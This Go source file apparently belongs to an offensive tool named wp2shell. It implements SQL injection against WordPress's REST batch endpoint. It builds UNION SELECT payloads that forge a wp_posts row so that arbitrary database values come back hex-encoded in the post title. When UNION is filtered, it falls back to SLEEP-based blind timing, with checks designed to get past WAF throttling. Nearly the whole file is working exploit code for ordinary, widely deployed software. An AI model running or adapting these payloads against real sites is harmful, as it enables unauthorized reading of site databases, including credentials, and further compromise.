package wp2shell

import (
	"context"
	"encoding/hex"
	"fmt"
	"net/http"
	"regexp"
	"time"
)

// unionColumns is wp_posts' own column count -- stable across every
// modern WordPress release (the table's shape hasn't changed in over a
// decade), so a UNION SELECT needs exactly this many expressions to
// line up against it. titleColumn is post_title, the one column the
// REST posts collection actually renders back into its JSON response.
const (
	unionColumns = 23
	titleColumn  = 6
)

// unionMarkerRe matches the "||HEX(value)||" wrapper the UNION reader
// below asks MySQL to build around whatever expression it's reading --
// a fixed, attacker-chosen delimiter that cannot occur in ordinary post
// content, so its presence in a response can only mean the forged row
// was rendered back.
var unionMarkerRe = regexp.MustCompile(`\|\|([0-9A-Fa-f]*)\|\|`)

// These are MySQL hex-literal encodings of fixed, non-sensitive wp_posts
// column values (a publish date, "publish", "post") needed to keep a
// forged row valid/renderable -- not target-specific data, the same
// fixed sentinel values any UNION-based WP_Post forgery needs regardless
// of which site it targets.
const (
	sentinelDate    = "0x323032302d30312d30312030303a30303a3030" // '2020-01-01 00:00:00'
	sentinelPublish = "0x7075626c697368"                         // 'publish'
	sentinelPost    = "0x706f7374"                               // 'post'
)

// unionSelectList builds the 23-expression SELECT list a UNION needs to
// line up against wp_posts, with expr's HEX-wrapped value sitting in
// the one column (post_title) the REST response actually renders back.
func unionSelectList(expr string) string {
	cols := make([]string, unionColumns)
	for i := 0; i < unionColumns; i++ {
		switch i + 1 {
		case 1:
			cols[i] = "999999" // ID: fake, unused post id
		case 3, 4, 15, 16:
			cols[i] = sentinelDate // post_date / *_gmt / post_modified / *_gmt
		case titleColumn:
			cols[i] = fmt.Sprintf("CONCAT(0x7c7c,HEX(CAST((%s)AS CHAR)),0x7c7c)", expr)
		case 8:
			cols[i] = sentinelPublish // post_status
		case 21:
			cols[i] = sentinelPost // post_type
		default:
			cols[i] = fmt.Sprintf("%d", i+1)
		}
	}
	out := cols[0]
	for _, c := range cols[1:] {
		out += "," + c
	}
	return out
}

// unionRead performs one in-band UNION read of expr against root's
// batch endpoint: "AND 1=0" kills the real base-query rows (so only the
// forged row is rendered -- without it, per_page=500 would also render
// up to 500 real posts and risk timing out), then UNION SELECTs the
// forged row whose title carries expr's value HEX-wrapped. Entirely
// read-only -- no row is written, the forged row exists only for the
// duration of this one request/response.
func unionRead(ctx context.Context, client *http.Client, root, expr string) (value string, rawReq string, ok bool) {
	payload := fmt.Sprintf("1) AND 1=0 UNION SELECT %s-- -", unionSelectList(expr))
	resp, err := postBatch(ctx, client, root, buildUnionPayload(payload))
	if err != nil {
		return "", "", false
	}
	match := unionMarkerRe.FindStringSubmatch(resp.body)
	if match == nil {
		return "", resp.rawReq, false
	}
	digits := match[1]
	if len(digits)%2 != 0 {
		digits = digits[:len(digits)-1]
	}
	decoded, err := hex.DecodeString(digits)
	if err != nil {
		return "", resp.rawReq, false
	}
	return string(decoded), resp.rawReq, true
}

// unionAvailable is a cheap, fixed, non-sensitive read ("SELECT 0x4f4b"
// = the literal string "OK") used purely to confirm the UNION read
// primitive itself works against this target, before trusting it for
// anything else.
func unionAvailable(ctx context.Context, client *http.Client, root string) (value string, rawReq string, ok bool) {
	value, rawReq, ok = unionRead(ctx, client, root, "SELECT 0x4f4b")
	return value, rawReq, ok && value == "OK"
}

// -- blind timing fallback, for a target whose UNION read is filtered
// (a WAF blocking "UNION SELECT" specifically, say) but the underlying
// author__not_in sink still injects ------------------------------------

// Triple-round, proportionally-scaling timing confirmation -- the same
// battle-tested discipline bbtool's own blindsqli/timebased.go and
// cmdinjection/timing.go already apply (see those files' own doc
// comments for the exact live false positives each round guards
// against): a fixed baseline-vs-injected delay alone can't tell a real
// injected sleep apart from a WAF/CDN's own reproducible throttle
// penalty on recognized attack-shaped payloads, and a single doubling
// round can't rule out a target whose own baseline latency is simply
// volatile. Requiring the observed delay to scale up proportionally
// across THREE independently-measured durations (1x/2x/5x) closes both
// gaps. Deliberately self-contained rather than importing blindsqli
// (a different package, with its own unrelated sqlContext/fetcher
// machinery this sink doesn't use) -- the CONSTANTS and ROUNDS mirror
// it exactly, not a weaker ad hoc version.
const (
	timingSleepSeconds        = 5
	timingMinGap              = 4 * time.Second
	timingScalingRatioMin     = 1.4
	timingThirdMultiplier     = 5
	timingThirdRatioMin       = 2.5
	timingBaselineVarianceCap = 2 * time.Second
	timingRoundPrecision      = time.Millisecond
)

// timingSleepCondition is the boolean-context MySQL sleep idiom used
// through the exact same author__not_in sink the boolean oracle uses --
// wrapped in a derived table (evaluated once) so it fires exactly once
// per request, not once per matched row.
func timingSleepCondition(seconds int) string {
	return fmt.Sprintf("0) AND (SELECT 1 FROM (SELECT SLEEP(%d))x)-- -", seconds)
}

func elapsedFetch(ctx context.Context, client *http.Client, root, payload string) (time.Duration, string, error) {
	start := time.Now()
	resp, err := postBatch(ctx, client, root, buildInjectPayload(payload))
	if err != nil {
		return 0, "", err
	}
	return time.Since(start), resp.rawReq, nil
}

// confirmTiming runs the proportional-scaling timing oracle with this
// package's real constants.
func confirmTiming(ctx context.Context, client *http.Client, root string) (gap1, gap2, gap3 time.Duration, rawReq string, ok bool) {
	return confirmTimingWith(ctx, client, root, timingSleepSeconds, timingMinGap, timingBaselineVarianceCap, timingScalingRatioMin, timingThirdMultiplier, timingThirdRatioMin)
}

// confirmTimingWith is confirmTiming's parameterized core -- split out
// so a test can use short, test-scale sleep durations and proportionally
// small gap/variance floors instead of the real 5s/4s/2s defaults,
// exactly the reason blindsqli/timebased.go's own timingBlindSQLiProbe
// exists separately from testTimingBlindSQLi.
func confirmTimingWith(ctx context.Context, client *http.Client, root string, sleepSecs int, gapFloor, varianceCap time.Duration, scalingRatioMin float64, thirdMultiplier int, thirdRatioMin float64) (gap1, gap2, gap3 time.Duration, rawReq string, ok bool) {
	base1, _, err := elapsedFetch(ctx, client, root, timingSleepCondition(0))
	if err != nil {
		return 0, 0, 0, "", false
	}
	base2, _, err := elapsedFetch(ctx, client, root, timingSleepCondition(0))
	if err != nil {
		return 0, 0, 0, "", false
	}
	variance := base2 - base1
	if variance < 0 {
		variance = -variance
	}
	if variance >= varianceCap {
		return 0, 0, 0, "", false // this target's own latency is too volatile to trust a timing oracle against
	}
	baseline := base1
	if base2 > baseline {
		baseline = base2
	}

	elapsed1, raw1, err := elapsedFetch(ctx, client, root, timingSleepCondition(sleepSecs))
	if err != nil || elapsed1-baseline < gapFloor {
		return 0, 0, 0, "", false
	}
	elapsed2, _, err := elapsedFetch(ctx, client, root, timingSleepCondition(sleepSecs*2))
	if err != nil || elapsed2-baseline < gapFloor {
		return 0, 0, 0, "", false
	}
	gap1 = elapsed1 - baseline
	gap2 = elapsed2 - baseline
	if float64(gap2)/float64(gap1) < scalingRatioMin {
		return 0, 0, 0, "", false
	}

	elapsed3, _, err := elapsedFetch(ctx, client, root, timingSleepCondition(sleepSecs*thirdMultiplier))
	if err != nil || elapsed3-baseline < gapFloor {
		return 0, 0, 0, "", false
	}
	gap3 = elapsed3 - baseline
	if float64(gap3)/float64(gap1) < thirdRatioMin {
		return 0, 0, 0, "", false
	}
	return gap1, gap2, gap3, raw1, true
}
